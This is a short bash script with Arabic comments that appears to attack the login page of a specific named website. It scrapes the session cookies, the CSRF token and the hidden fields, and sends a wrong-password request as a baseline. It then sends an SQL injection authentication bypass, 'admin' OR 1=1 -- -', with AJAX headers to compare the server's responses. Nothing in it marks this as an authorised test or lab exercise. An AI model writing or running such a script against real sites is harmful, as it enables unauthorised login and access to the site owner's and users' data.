#!/bin/bash
SITE="https://mohamed-saad-elmomaiz.com"

echo "=== 1. سحب الكوكيز والتوكن والحقول المخفية ==="
curl -s -c cookies.txt -A "Mozilla/5.0" "$SITE/login.php" > login.html
CSRF=$(grep -oE 'name="csrf_token"\s+value="[^"]+"' login.html | cut -d'"' -f4 | head -1)

echo "الحقول المخفية اللي بالصفحة:"
grep -oE '<input[^>]+>' login.html | grep -iE 'hidden|device|fp|token' | head -5
echo ""

echo "=== 2. إرسال طلب تسجيل دخول طبيعي (باسورد غلط) مع هيدرز AJAX ==="
# نرسل هيدرز AJAX عشان السيرفر يعرف إنه طلب جافاسكربت ويرد JSON
RESP_NORMAL=$(curl -s -b cookies.txt -c cookies.txt -A "Mozilla/5.0" \
  -H "X-Requested-With: XMLHttpRequest" \
  -H "Accept: application/json, text/javascript, */*; q=0.01" \
  -X POST "$SITE/login_process.php" \
  -F "username=admin" -F "password=wrongpassword123" -F "csrf_token=$CSRF")
echo "رد الباسورد الغلط: $RESP_NORMAL"

echo -e "\n=== 3. إرسال ضربة SQL Injection مع نفس الهيدرز ==="
RESP_SQL=$(curl -s -b cookies.txt -c cookies.txt -A "Mozilla/5.0" \
  -H "X-Requested-With: XMLHttpRequest" \
  -H "Accept: application/json, text/javascript, */*; q=0.01" \
  -X POST "$SITE/login_process.php" \
  -F "username=admin' OR 1=1 -- -" -F "password=admin" -F "csrf_token=$CSRF")
echo "رد ضربة SQL: $RESP_SQL"
